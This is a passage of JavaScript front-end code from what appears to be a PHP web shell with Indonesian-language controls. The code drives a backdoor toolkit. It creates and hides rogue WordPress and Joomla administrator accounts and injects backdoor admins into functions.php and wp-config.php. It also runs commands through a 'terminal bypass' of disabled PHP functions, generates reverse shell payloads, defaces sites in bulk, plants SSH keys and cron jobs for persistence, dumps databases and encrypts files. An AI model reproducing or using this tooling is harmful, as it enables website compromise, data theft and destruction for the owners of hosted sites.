            var opt=document.createElement('option');opt.value=t.domain;
            var icon=t.exists?(t.cms==='wordpress'?'🔵':(t.cms==='joomla'?'🟠':'🌐')):'⚠️';
            opt.textContent=icon+' '+t.domain+(t.exists?'':' (no root)');
            if(t.root===curRoot){opt.selected=true;opt.textContent='▶ '+opt.textContent}
            opt.disabled=!t.exists;
            sel.appendChild(opt);
        });
    });
}
function doJump(domain){if(!domain)return;fmJsonReq('?ajax=1',{jump_to:domain},function(r){if(!r.ok){alert('Gagal: '+(r.err||'unknown'));return}var hex='';for(var i=0;i<r.path.length;i++)hex+=(r.path.charCodeAt(i)<16?'0':'')+r.path.charCodeAt(i).toString(16);window.location.href='<?= $self ?>?d='+hex})}

/* WP */
/* WP */
function wpCreate(){
    var msg=document.getElementById('wpmsg'),res=document.getElementById('wpresult');
    msg.innerHTML='Mencari WP...';res.innerHTML='';
    fmJsonReq('?ajax=1',{wpadmin:'1',path:document.getElementById('wpPath').value},function(r){
        if(r.ok){
            msg.innerHTML='<span style="color:#00bfff">✅ OK</span>';
            res.innerHTML='<div style="background:#000;border:1px solid #00bfff;padding:10px;border-radius:4px;color:#ccc"><b>URL:</b> <a href="'+r.login_url+'" target="_blank" style="color:#00bfff">'+r.login_url+'</a><br><b>User:</b> <code>'+r.username+'</code><br><b>Pass:</b> <code>'+r.password+'</code></div>';
        } else {
            msg.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'gagal')+(r.msg?' — '+r.msg:'')+'</span>'+(r.debug?'<pre style="color:#888;font-size:11px;margin-top:5px">'+r.debug+'</pre>':'');
        }
    });
}
function wpList(){
    var msg=document.getElementById('wpmsg'),list=document.getElementById('wpAdminList');
    msg.innerHTML='Memuat...';list.innerHTML='';
    fmJsonReq('?ajax=1',{wplist:'1',path:document.getElementById('wpPath').value},function(r){
        if(!r.ok){msg.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'gagal')+(r.msg?' — '+r.msg:'')+'</span>'+(r.debug?'<pre style="color:#888;font-size:11px;margin-top:5px">'+r.debug+'</pre>':'');return}
        if(!r.admins.length){msg.innerHTML='<span style="color:#888">Tidak ada admin.</span>';list.innerHTML='';return}
        var html='<div style="margin-bottom:10px;padding:10px;background:#0a0a0a;border:1px solid #222;border-radius:6px">' +
            '<b style="color:#00bfff">Bulk action (' + r.admins.length + ' admin):</b><br><br>' +
            '<button class="btn btn-danger" onclick="wpBulkDelete()">🗑️ Delete Selected</button> ' +
            '<button class="btn btn-pack" onclick="wpBulkHide(1)">🙈 Hide Selected</button> ' +
            '<button class="btn" onclick="wpBulkHide(0)">👁️ Unhide Selected</button> ' +
            '<span id="wp_selected_count" style="color:#888;font-size:12px;margin-left:10px">0 selected</span>' +
            '</div>';
        html += '<table class="tool-table"><tr>' +
            '<th style="width:30px"><input type="checkbox" id="wp_select_all" onchange="wpToggleAll(this.checked)"></th>' +
            '<th>ID</th><th>User</th><th>Email</th><th>Display</th><th>Status</th></tr>';
        r.admins.forEach(function(u){
            var hideBadge = u.hidden ? '<span style="color:#ffcc00">🙈 hidden</span>' : '<span style="color:#00bfff">✅ visible</span>';
            html += '<tr>' +
                '<td><input type="checkbox" class="wp_chk" value="' + u.ID + '" onchange="wpUpdateCount()"></td>' +
                '<td>' + u.ID + '</td>' +
                '<td><code>' + u.username + '</code></td>' +
                '<td>' + u.email + '</td>' +
                '<td>' + u.display + '</td>' +
                '<td>' + hideBadge + '</td>' +
                '</tr>';
        });
        html += '</table>';
        list.innerHTML=html;
        msg.innerHTML='<span style="color:#00bfff">✅ '+r.admins.length+' admin</span>';
    });
}
function wpToggleAll(checked){
    document.querySelectorAll('.wp_chk').forEach(function(c){ c.checked = checked; });
    wpUpdateCount();
}
function wpUpdateCount(){
    var count = document.querySelectorAll('.wp_chk:checked').length;
    var el = document.getElementById('wp_selected_count');
    if (el) el.textContent = count + ' selected';
}
function wpGetSelected(){
    var ids = [];
    document.querySelectorAll('.wp_chk:checked').forEach(function(c){ ids.push(c.value); });
    return ids;
}
function wpBulkDelete(){
    var ids = wpGetSelected();
    if (!ids.length) return alert('Pilih minimal 1 admin');
    if (!confirm('⚠️ Yakin HAPUS ' + ids.length + ' admin?\n\nTidak bisa dibatalkan!')) return;
    var msg = document.getElementById('wpmsg');
    msg.innerHTML = '⏳ Menghapus ' + ids.length + ' admin...';
    var fd = new FormData();
    fd.append('wpdelete', '1');
    fd.append('path', document.getElementById('wpPath').value);
    ids.forEach(function(id){ fd.append('ids[]', id); });
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '?ajax=1', true);
    xhr.setRequestHeader('X-Requested-With', 'XMLHttpRequest');
    xhr.onreadystatechange = function(){
        if (xhr.readyState !== 4) return;
        var r; try { r = JSON.parse(xhr.responseText); } catch(e) { msg.innerHTML = '<span style="color:#ff4444">Parse error</span>'; return; }
        if (!r.ok) { msg.innerHTML = '<span style="color:#ff4444">❌ ' + (r.err||'unknown') + '</span>'; return; }
        msg.innerHTML = '<span style="color:#00bfff">✅ ' + r.deleted.length + ' admin dihapus</span>';
        setTimeout(wpList, 500);
    };
    xhr.send(fd);
}
function wpBulkHide(hide){
    var ids = wpGetSelected();
    if (!ids.length) return alert('Pilih minimal 1 admin');
    var action = hide ? 'HIDE' : 'UNHIDE';
    if (!confirm(action + ' ' + ids.length + ' admin?')) return;
    var msg = document.getElementById('wpmsg');
    msg.innerHTML = '⏳ ' + action + ' ' + ids.length + ' admin...';
    var fd = new FormData();
    fd.append('wphide', '1');
    fd.append('path', document.getElementById('wpPath').value);
    fd.append('hide', hide ? '1' : '0');
    ids.forEach(function(id){ fd.append('ids[]', id); });
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '?ajax=1', true);
    xhr.setRequestHeader('X-Requested-With', 'XMLHttpRequest');
    xhr.onreadystatechange = function(){
        if (xhr.readyState !== 4) return;
        var r; try { r = JSON.parse(xhr.responseText); } catch(e) { msg.innerHTML = '<span style="color:#ff4444">Parse error</span>'; return; }
        if (!r.ok) { msg.innerHTML = '<span style="color:#ff4444">❌ ' + (r.err||'unknown') + '</span>'; return; }
        msg.innerHTML = '<span style="color:#00bfff">✅ ' + r.updated.length + ' admin di-' + action.toLowerCase() + '</span>';
        setTimeout(wpList, 500);
    };
    xhr.send(fd);
}
function wpUsers(){
    var msg=document.getElementById('wpmsg'),list=document.getElementById('wpAdminList');
    msg.innerHTML='Memuat...';list.innerHTML='';
    fmJsonReq('?ajax=1',{wpusers:'1',path:document.getElementById('wpPath').value},function(r){
        if(!r.ok){msg.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>';return}
        var html='<table class="tool-table"><tr><th>ID</th><th>Login</th><th>Email</th><th>Roles</th><th>Registered</th></tr>';
        r.users.forEach(function(u){html+='<tr><td>'+u.ID+'</td><td><code>'+u.login+'</code></td><td>'+u.email+'</td><td>'+u.roles+'</td><td>'+u.registered+'</td></tr>'});
        list.innerHTML=html+'</table>';
        msg.innerHTML='<span style="color:#00bfff">✅ '+r.users.length+' user</span>';
    });
}
function wpConfig(){
    var msg=document.getElementById('wpmsg'),res=document.getElementById('wpresult');
    msg.innerHTML='Membaca...';res.innerHTML='';
    fmJsonReq('?ajax=1',{wpconfig:'1',path:document.getElementById('wpPath').value},function(r){
        if(!r.ok){msg.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>';return}
        msg.innerHTML='<span style="color:#00bfff">✅</span>';
        res.innerHTML='<pre style="background:#111;border:1px solid #333;padding:10px;color:#ccc;overflow:auto;max-height:400px;font-size:12px">'+r.config.replace(/</g,'&lt;')+'</pre>';
    });
}
function wpInjectFunc(){
    var res=document.getElementById('inj_result');
    var u=document.getElementById('inj_user').value,p=document.getElementById('inj_pass').value,e=document.getElementById('inj_email').value;
    if(!u||!p||!e)return alert('Isi username, password, email');
    if(!confirm('Inject ke functions.php?'))return;
    res.innerHTML='⏳ Injecting...';
    fmJsonReq('?ajax=1',{wp_inject_func:'1',path:document.getElementById('wpPath').value,inj_user:u,inj_pass:p,inj_email:e,inj_oneshot:document.getElementById('inj_oneshot').checked?'1':'0'},function(r){
        if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'unknown')+'</span>';return}
        res.innerHTML='<div style="padding:10px;background:#111;border:1px solid #00bfff;border-radius:6px"><p style="color:#00bfff;font-weight:bold">✅ Injected</p><p style="font-size:12px;color:#ccc">Path: <code>'+r.path+'</code></p><p style="font-size:12px;color:#ccc">Theme: <code>'+r.theme+'</code></p><p style="font-size:12px;color:#00bfff">👤 '+r.username+' / '+r.password+'</p><p style="font-size:12px;color:#ffcc00">'+r.note+'</p></div>';
    });
}
function wpInjectWpc(){
    var res=document.getElementById('wpc_result');
    var u=document.getElementById('wpc_user').value,p=document.getElementById('wpc_pass').value,e=document.getElementById('wpc_email').value,variant=document.getElementById('wpc_variant').value;
    if(!u||!p||!e)return alert('Isi username, password, email');
    if(!confirm('⚠️ Inject ke wp-config.php?\n\nVariant: '+variant+'\n\nLanjut?'))return;
    res.innerHTML='⏳ Injecting...';
    fmJsonReq('?ajax=1',{wp_inject_wpc:'1',path:document.getElementById('wpPath').value,wpc_user:u,wpc_pass:p,wpc_email:e,wpc_variant:variant,wpc_oneshot:document.getElementById('wpc_oneshot').checked?'1':'0'},function(r){
        if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'unknown')+'</span>';return}
        res.innerHTML='<div style="padding:10px;background:#111;border:1px solid #ff4444;border-radius:6px"><p style="color:#ffcc00;font-weight:bold">⚠️ Injected — test WP sekarang</p><p style="font-size:12px;color:#ccc">Path: <code>'+r.path+'</code></p><p style="font-size:12px;color:#ccc">Variant: <code>'+r.variant+'</code></p><p style="font-size:12px;color:#ccc">Backup: <code>'+r.backup+'</code></p><p style="font-size:12px;color:#00bfff">👤 '+r.username+' / '+r.password+'</p><p style="font-size:12px;color:#ff4444">⚠️ Kalau WP 500: restore dari backup via File Manager!</p></div>';
    });
}

/* JOOMLA */
function jCreate(){var msg=document.getElementById('jMsg'),res=document.getElementById('jResult');msg.innerHTML='Mencari Joomla...';res.innerHTML='';fmJsonReq('?ajax=1',{jadmin:'1',path:document.getElementById('jPath').value},function(r){if(r.ok){msg.innerHTML='<span style="color:#00bfff">✅ OK</span>';res.innerHTML='<div style="background:#000;border:1px solid #00bfff;padding:10px;border-radius:4px;color:#ccc"><b>URL:</b> <a href="'+r.admin_url+'" target="_blank" style="color:#00bfff">'+r.admin_url+'</a><br><b>User:</b> <code>'+r.username+'</code><br><b>Pass:</b> <code>'+r.password+'</code></div>'}else msg.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>'})}
function jList(){var msg=document.getElementById('jMsg'),list=document.getElementById('jAdminList');msg.innerHTML='Memuat...';list.innerHTML='';fmJsonReq('?ajax=1',{jlist:'1',path:document.getElementById('jPath').value},function(r){if(!r.ok){msg.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>';return}var html='<table class="tool-table"><tr><th>ID</th><th>User</th><th>Email</th><th>Group</th></tr>';r.admins.forEach(function(u){html+='<tr><td>'+u.ID+'</td><td><code>'+u.username+'</code></td><td>'+u.email+'</td><td>'+u.group+'</td></tr>'});list.innerHTML=html+'</table>'})}
function jConfig(){var msg=document.getElementById('jMsg'),res=document.getElementById('jResult');msg.innerHTML='Membaca...';res.innerHTML='';fmJsonReq('?ajax=1',{jconfig:'1',path:document.getElementById('jPath').value},function(r){if(!r.ok){msg.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>';return}msg.innerHTML='<span style="color:#00bfff">✅</span>';res.innerHTML='<pre style="background:#111;border:1px solid #333;padding:10px;color:#ccc;overflow:auto;max-height:400px;font-size:12px">'+r.config.replace(/</g,'&lt;')+'</pre>'})}

/* CPANEL FM UPLOAD */
function fmStartUpload(){
    var files=document.getElementById('fmUploadFile').files;
    if(!files.length)return alert('Pilih file dulu');
    var dir=<?= json_encode($fmDir ?: '/') ?>;
    var wrap=document.getElementById('fmProgWrap'),bar=document.getElementById('fmProgBar'),msg=document.getElementById('fmUploadMsg');
    wrap.style.display='block';bar.style.width='0%';
    var CHUNK=512*1024,idxFile=0;
    function uploadNext(){
        if(idxFile>=files.length){msg.innerHTML='<span style="color:#00bfff">✅ Semua selesai.</span>';setTimeout(()=>location.reload(),900);return}
        var f=files[idxFile],total=Math.max(1,Math.ceil(f.size/CHUNK)),cur=0;
        function nextChunk(){
            if(cur>=total){idxFile++;uploadNext();return}
            var start=cur*CHUNK,end=Math.min(start+CHUNK,f.size),blob=f.slice(start,end);
            var fd=new FormData();fd.append('fm_upload','1');fd.append('fm_upload_dir',dir);fd.append('fm_upload_name',f.name);fd.append('index',cur);fd.append('total',total);fd.append('blob',blob,'part');
            var xhr=new XMLHttpRequest();xhr.open('POST','?ajax=1',true);xhr.setRequestHeader('X-Requested-With','XMLHttpRequest');
            xhr.onreadystatechange=function(){
                if(xhr.readyState!==4)return;
                var res;try{res=JSON.parse(xhr.responseText)}catch(e){res={ok:false,err:'parse'}}
                if(!res.ok){msg.innerHTML='<span style="color:#ff4444">❌ Chunk '+cur+' gagal.</span>';setTimeout(nextChunk,800);return}
                cur++;bar.style.width=Math.round((cur/total)*100)+'%';msg.innerHTML=f.name+' ('+cur+'/'+total+')';
                if(res.done){msg.innerHTML='<span style="color:#00bfff">✅ '+f.name+' ('+res.size+' byte)</span>';idxFile++;uploadNext()}
                else{nextChunk()}
            };
            xhr.send(fd);
        }
        nextChunk();
    }
    uploadNext();
}

/* TERMINAL BYPASS */
function tbRun(evt){
    evt.preventDefault();
    var cmd=document.getElementById('tb_cmd').value;
    var res=document.getElementById('tb_result');
    if(!cmd)return;
    res.innerHTML='⏳ Menjalankan... (coba 12 method)';
    fmJsonReq('?ajax=1',{terminal_bypass:'1',tb_cmd:cmd},function(r){
        if(!r.ok){
            var h='<div style="padding:10px;background:#111;border:1px solid #ff4444;border-radius:4px">';
            h+='<p style="color:#ff4444;font-weight:bold">❌ Semua RCE gagal</p>';
            h+='<p style="color:#ffcc00;font-size:11px">Disabled: <code>'+(r.disabled||[]).join(', ')+'</code></p>';
            if(r.imap_ssrf&&r.imap_ssrf.open_ports&&r.imap_ssrf.open_ports.length){h+='<div style="margin-top:8px;padding:8px;background:#000;border:1px solid #ff9900;border-radius:4px"><b style="color:#ff9900">📡 IMAP SSRF: open ports</b> <code style="color:#ccc">'+r.imap_ssrf.open_ports.join(', ')+'</code></div>'}
            if(r.attempts){h+='<div style="margin-top:8px;font-size:11px;color:#888"><b>Attempts:</b><br>';for(var k in r.attempts){h+='<code>['+k+']</code> '+r.attempts[k]+'<br>'}h+='</div>'}
            h+='</div>';
            res.innerHTML=h;
            return;
        }
        var methodColor={shell_exec:'#00bfff',exec:'#00bfff',system:'#00bfff',passthru:'#00bfff',proc_open:'#ffcc00',popen:'#ffcc00',cgi:'#ff9900',ld_preload:'#ff9900',ffi:'#00ff88',mail_ld_preload:'#00ff88',imagick:'#ff00ff',imap:'#ff9900'}[r.method]||'#888';
        var h='<div style="padding:10px;background:#111;border:1px solid #00bfff;border-radius:4px">';
        h+='<div style="margin-bottom:6px"><b style="color:'+methodColor+'">⚡ Method: '+r.method+'</b>';
        if(r.disabled&&r.disabled.length)h+='<span style="color:#666;font-size:11px"> (disabled: '+r.disabled.length+')</span>';
        h+='</div>';
        h+='<pre style="color:#ccc;margin:0;white-space:pre-wrap;word-break:break-all;max-height:400px;overflow:auto;background:#000;padding:10px;border-radius:4px">'+(r.output||'').replace(/</g,'&lt;')+'</pre>';
        h+='</div>';
        res.innerHTML=h;
    });
}

/* EXTRAS */
function doFileSearch(){var res=document.getElementById('fs_result');res.innerHTML='Mencari...';fmJsonReq('?ajax=1',{file_search:'1',search_dir:document.getElementById('fs_dir').value,search_pattern:document.getElementById('fs_pat').value,search_content:document.getElementById('fs_content').value},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}if(!r.results.length){res.innerHTML='<span style="color:#888">Tidak ada hasil.</span>';return}var h='<table class="tool-table"><tr><th>Path</th><th>Size</th><th>Type</th></tr>';r.results.forEach(function(f){h+='<tr><td><code>'+f.path.replace(/</g,'&lt;')+'</code></td><td>'+(f.is_dir?'--':(f.size/1024).toFixed(1)+' KB')+'</td><td>'+(f.is_dir?'dir':'file')+'</td></tr>'});res.innerHTML=h+'</table>'})}
function doBulkReplace(){var res=document.getElementById('br_result');if(!confirm('Yakin replace?'))return;res.innerHTML='Memproses...';fmJsonReq('?ajax=1',{bulk_replace:'1',br_dir:document.getElementById('br_dir').value,br_search:document.getElementById('br_search').value,br_replace:document.getElementById('br_replace').value,br_ext:document.getElementById('br_ext').value},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}res.innerHTML='<span style="color:#00bfff">✅ '+r.count+' replace dalam '+r.files+' file.</span>'})}
function doPortScan(){var res=document.getElementById('ps_result');res.innerHTML='Scanning...';fmJsonReq('?ajax=1',{port_scan:'1',ps_host:document.getElementById('ps_host').value,ps_ports:document.getElementById('ps_ports').value},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}if(!r.open.length){res.innerHTML='<span style="color:#888">Tidak ada port terbuka.</span>';return}res.innerHTML='<span style="color:#00bfff">🔓 Open: '+r.open.join(', ')+'</span>'})}
function genRevShell(){var res=document.getElementById('rs_result');res.innerHTML='...';fmJsonReq('?ajax=1',{revshell:'1',rs_ip:document.getElementById('rs_ip').value,rs_port:document.getElementById('rs_port').value,rs_type:document.getElementById('rs_type').value},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}res.innerHTML='<div style="background:#111;border:1px solid #333;padding:10px;color:#ccc;overflow:auto"><code style="white-space:pre-wrap;word-break:break-all">'+r.payload.replace(/</g,'&lt;')+'</code><br><button class="btn" onclick="navigator.clipboard.writeText(this.previousElementSibling.textContent)">📋 Copy</button></div>'})}
function doMassDeface(){var res=document.getElementById('md_result');if(!confirm('Yakin deface SEMUA index?'))return;res.innerHTML='...';fmJsonReq('?ajax=1',{mass_deface:'1',md_dir:document.getElementById('md_dir').value,md_html:document.getElementById('md_html').value,md_filename:document.getElementById('md_filename').value},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}res.innerHTML='<span style="color:#00bfff">✅ '+r.count+' file terdeface.</span>'})}

/* DEPLOY */
function deployWpZip(){var res=document.getElementById('depWpResult'),f=document.getElementById('depWpZip').files[0];if(!f)return alert('Pilih zip');res.innerHTML='Uploading...';var fd=new FormData();fd.append('wpdeploy','1');fd.append('path',document.getElementById('depWpPath').value);fd.append('wpdeploy_type',document.getElementById('depWpType').value);fd.append('wpzip',f);var xhr=new XMLHttpRequest();xhr.open('POST','?ajax=1',true);xhr.setRequestHeader('X-Requested-With','XMLHttpRequest');xhr.onreadystatechange=function(){if(xhr.readyState===4){try{var r=JSON.parse(xhr.responseText);res.innerHTML=r.ok?'<span style="color:#00bfff">✅ '+r.path+'</span>':'<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>'}catch(e){res.innerHTML='<span style="color:#ff4444">parse</span>'}}};xhr.send(fd)}
function deployJoomlaZip(){var res=document.getElementById('depJResult'),f=document.getElementById('depJZip').files[0];if(!f)return alert('Pilih zip');res.innerHTML='Uploading...';var fd=new FormData();fd.append('jdeploy','1');fd.append('path',document.getElementById('depJPath').value);fd.append('jzip',f);var xhr=new XMLHttpRequest();xhr.open('POST','?ajax=1',true);xhr.setRequestHeader('X-Requested-With','XMLHttpRequest');xhr.onreadystatechange=function(){if(xhr.readyState===4){try{var r=JSON.parse(xhr.responseText);res.innerHTML=r.ok?'<span style="color:#00bfff">✅ '+r.path+'</span>':'<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>'}catch(e){res.innerHTML='<span style="color:#ff4444">parse</span>'}}};xhr.send(fd)}
function doCpanelBackup(){var res=document.getElementById('depBackupResult');res.innerHTML='Backup...';fmJsonReq('?ajax=1',{cpanelbackup:'1'},function(r){res.innerHTML=r.ok?'<span style="color:#00bfff">✅ Backup dibuat</span>':'<span style="color:#ff4444">❌ Gagal</span>'})}

/* CRYPTO */
function doCrypto(){var res=document.getElementById('cr_result');res.innerHTML='...';fmJsonReq('?ajax=1',{crypto:'1',cr_path:document.getElementById('cr_path').value,cr_key:document.getElementById('cr_key').value,cr_mode:document.getElementById('cr_mode').value},function(r){res.innerHTML=r.ok?'<span style="color:#00bfff">✅ '+r.path+' ('+r.size+' b)</span>':'<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>'})}
function doDbDump(){var res=document.getElementById('dd_result');res.innerHTML='Dumping...';fmJsonReq('?ajax=1',{dbdump:'1',dd_host:document.getElementById('dd_host').value,dd_user:document.getElementById('dd_user').value,dd_pass:document.getElementById('dd_pass').value,dd_name:document.getElementById('dd_name').value,dd_out:document.getElementById('dd_out').value},function(r){res.innerHTML=r.ok?'<span style="color:#00bfff">✅ '+r.path+' ('+r.size+' b, '+r.tables+' tabel)</span>':'<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>'})}
function doSshKey(){var res=document.getElementById('sk_result');res.innerHTML='...';fmJsonReq('?ajax=1',{sshkey:'1',sk_key:document.getElementById('sk_key').value},function(r){res.innerHTML=r.ok?'<span style="color:#00bfff">✅ '+(r.already_exists?'Sudah ada':'Ditambah')+' di '+r.path+'</span>':'<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>'})}
function doCronInject(){var res=document.getElementById('ci_result');res.innerHTML='...';fmJsonReq('?ajax=1',{croninject:'1',ci_line:document.getElementById('ci_line').value},function(r){res.innerHTML=r.ok?'<span style="color:#00bfff">✅ Cron ditambah</span>':'<span style="color:#ff4444">❌ '+(r.err||'gagal')+'</span>'})}

/* MASS CMS */
function doGrabDomains(){var res=document.getElementById('gd_result');res.innerHTML='Grab...';fmJsonReq('?ajax=1',{grab_domains:'1'},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}if(!r.domains.length){res.innerHTML='<span style="color:#888">Tidak ada domain.</span>';return}var h='<table class="tool-table"><tr><th>Domain</th><th>Root</th><th>Type</th></tr>';r.domains.forEach(function(d){h+='<tr><td><code>'+(d.domain||'').replace(/</g,'&lt;')+'</code></td><td>'+(d.root||'').replace(/</g,'&lt;')+'</td><td>'+(d.type||'')+'</td></tr>'});res.innerHTML=h+'</table>'})}
function doAutoGrabCms(){
    var res=document.getElementById('agc_result');
    res.innerHTML='⏳ Scanning... (30-90s, parallel scan + DB)';
    fmJsonReq('?ajax=1',{auto_grab_cms:'1'},function(r){
        if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌ '+(r.err||'unknown')+'</span>';return}
        var s=r.stats;
        var h='<div style="padding:10px;background:#0a0a0a;border:1px solid #00bfff;border-radius:6px;margin-bottom:15px"><b style="color:#00bfff">Summary:</b> 👥 <b>'+s.users+'</b> user | 🌐 <b>'+s.domains+'</b> domain | 🔵 <b style="color:#00bfff">'+s.wp+'</b> WP | 🟠 <b style="color:#ff9900">'+s.joomla+'</b> Joomla | 🌐 <b style="color:#888">'+s.other+'</b> other';
        if(s.fallback_used)h+='<br><span style="color:#ffcc00;font-size:12px">⚡ Smart scan + admin detail</span>';
        h+='</div>';
        if(!r.users.length){res.innerHTML=h+'<p style="color:#888">Tidak ada domain.</p>';return}
        r.users.forEach(function(u){
            h+='<div style="margin-bottom:15px;padding:10px;background:#050505;border:1px solid #222;border-radius:6px">';
            h+='<div style="margin-bottom:8px;padding-bottom:6px;border-bottom:1px solid #222"><b style="color:#00bfff">👤 '+u.user+'</b> <span style="color:#666;font-size:12px">('+u.count+' domain)</span></div>';
            h+='<table class="tool-table"><tr><th>Domain</th><th>CMS</th><th>Admin</th><th>Source</th><th>Root</th><th>Aksi</th></tr>';
            u.domains.forEach(function(d,idx){
                var icon,color;
                if(d.cms==='wordpress'){icon='🔵 WP';color='#00bfff'}
                else if(d.cms==='joomla'){icon='🟠 Joomla';color='#ff9900'}
                else if(d.exists){icon='🌐 other';color='#888'}
                else{icon='⚠️';color='#666'}
                var srcIcon=d.source==='smart_scan'?'⚡':'📡';
                var srcColor=d.source==='smart_scan'?'#ffcc00':'#666';
                var hex='';for(var i=0;i<d.root.length;i++)hex+=(d.root.charCodeAt(i)<16?'0':'')+d.root.charCodeAt(i).toString(16);
                var adminCount=d.admin_count||0;
                var adminColor=adminCount===0?'#666':(adminCount>2?'#ff4444':'#00bfff');
                var adminCell=adminCount>0?'<span style="color:'+adminColor+';font-weight:bold">'+adminCount+'</span>':'<span style="color:#666">0</span>';
                h+='<tr><td><b>'+d.domain+'</b>';
                if(d.admin_url)h+='<br><a href="'+d.admin_url+'" target="_blank" style="color:#00bfff;font-size:11px">'+d.admin_url+'</a>';
                h+='</td><td style="color:'+color+';font-weight:bold">'+icon+'</td><td>'+adminCell+'</td><td style="color:'+srcColor+';font-size:11px">'+srcIcon+' '+d.source+'</td><td style="font-size:11px"><code>'+(d.root||'-').replace(/</g,'&lt;')+'</code></td><td>';
                h+='<a class="btn" href="<?= $self ?>?d='+hex+'" style="text-decoration:none;display:inline-block;padding:3px 8px;font-size:11px">📂</a>';
                if(d.cms==='wordpress')h+=' <button class="btn" style="padding:3px 8px;font-size:11px" onclick="quickCreate(\''+(d.root||'').replace(/'/g,"\\'")+'\',\'wordpress\')">🚀</button>';
                else if(d.cms==='joomla')h+=' <button class="btn" style="padding:3px 8px;font-size:11px" onclick="quickCreate(\''+(d.root||'').replace(/'/g,"\\'")+'\',\'joomla\')">🚀</button>';
                h+='</td></tr>';
                if(d.admins&&d.admins.length>0){
                    h+='<tr><td colspan="6" style="padding:6px 12px;background:#080808;border:none"><details><summary style="cursor:pointer;color:#aaa;font-size:11px">📋 '+d.admins.length+' admin detail</summary><ul style="font-size:11px;margin-top:4px">';
                    d.admins.forEach(function(a){h+='<li><code>'+a.username+'</code> — '+(a.email||'-')+' — <span style="color:#888">'+(a.registered||'-')+'</span></li>'});
                    h+='</ul></details></td></tr>';
                }
            });
            h+='</table></div>';
        });
        res.innerHTML=h;
    });
}
function doMassScan(){var res=document.getElementById('mass_result');res.innerHTML='Scanning...';fmJsonReq('?ajax=1',{mass_scan:'1',scan_root:document.getElementById('mass_root').value,scan_depth:document.getElementById('mass_depth').value},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}if(!r.sites.length){res.innerHTML='<span style="color:#888">Tidak ada CMS.</span>';return}var h='<table class="tool-table"><tr><th>Type</th><th>Path</th><th>Aksi</th></tr>';r.sites.forEach(function(s){var hex='';for(var i=0;i<s.path.length;i++)hex+=(s.path.charCodeAt(i)<16?'0':'')+s.path.charCodeAt(i).toString(16);h+='<tr><td>'+(s.type==='wordpress'?'🔵 WP':'🟠 Joomla')+'</td><td><code>'+s.path.replace(/</g,'&lt;')+'</code></td><td><button class="btn" onclick="quickCreate(\''+s.path.replace(/'/g,"\\'")+'\',\''+s.type+'\')">+ Admin</button> <a class="btn" href="<?= $self ?>?d='+hex+'" style="text-decoration:none;display:inline-block">📂 Buka</a></td></tr>'});res.innerHTML=h+'</table>'})}
function doMassCreateAll(){var res=document.getElementById('mass_result');if(!confirm('Create admin di SEMUA CMS?'))return;res.innerHTML='...';fmJsonReq('?ajax=1',{mass_create:'1',scan_root:document.getElementById('mass_root').value},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}if(!r.results.length){res.innerHTML='<span style="color:#888">Tidak ada CMS.</span>';return}var ok=0,fail=0;var h='<table class="tool-table"><tr><th>Status</th><th>Type</th><th>Path</th><th>User</th><th>Pass</th><th>URL</th></tr>';r.results.forEach(function(x){if(x.ok){ok++;h+='<tr><td style="color:#00bfff">✅</td><td>'+(x.type==='wordpress'?'WP':'Joomla')+'</td><td><code>'+x.path.replace(/</g,'&lt;')+'</code></td><td><code>'+x.username+'</code></td><td><code>'+x.password+'</code></td><td>'+(x.login_url||x.admin_url||'-')+'</td></tr>'}else{fail++;h+='<tr><td style="color:#ff4444">❌</td><td>'+(x.type==='wordpress'?'WP':'Joomla')+'</td><td><code>'+x.path.replace(/</g,'&lt;')+'</code></td><td colspan="3">'+(x.err||'')+'</td></tr>'}});res.innerHTML='<p style="color:#00bfff">✅ '+ok+' OK, ❌ '+fail+' fail</p>'+h+'</table>'})}
function quickCreate(path,type){var field=type==='wordpress'?'wpPath':'jPath';var tab=type==='wordpress'?'wp':'joomla';document.getElementById(field).value=path;var btn=document.querySelector('.tab-btn[onclick*="'+tab+'"]');if(btn)btn.click();setTimeout(function(){if(type==='wordpress')wpCreate();else jCreate()},100)}

/* PRIVESC */
function runPrivesc(){var res=document.getElementById('privesc_result');res.innerHTML='Scanning... (30-60s)';fmJsonReq('?ajax=1',{privesc:'1'},function(r){if(!r.ok){res.innerHTML='<span style="color:#ff4444">❌</span>';return}var s=r.summary;var h='<div style="padding:10px;background:#0a0a0a;border:1px solid #00bfff;border-radius:6px;margin-bottom:10px"><b style="color:#00bfff">Summary:</b> <span style="color:#ff4444">🔥 '+s.vuln+' vuln</span> | <span style="color:#ffcc00">⚠️ '+s.manual+' manual</span> | <span style="color:#888">Total: '+s.total+'</span></div>';h+='<table class="tool-table"><tr><th>Vector</th><th>Status</th><th>Detail</th><th>Hint</th></tr>';r.results.forEach(function(x){var icon=x.status==='vuln'?'🔥':(x.status==='manual'?'⚠️':(x.status==='info'?'ℹ️':'✅'));var color=x.status==='vuln'?'#ff4444':(x.status==='manual'?'#ffcc00':(x.status==='info'?'#888':'#00bfff'));h+='<tr><td><b>'+x.name+'</b></td><td style="color:'+color+'">'+icon+' '+x.status+'</td><td 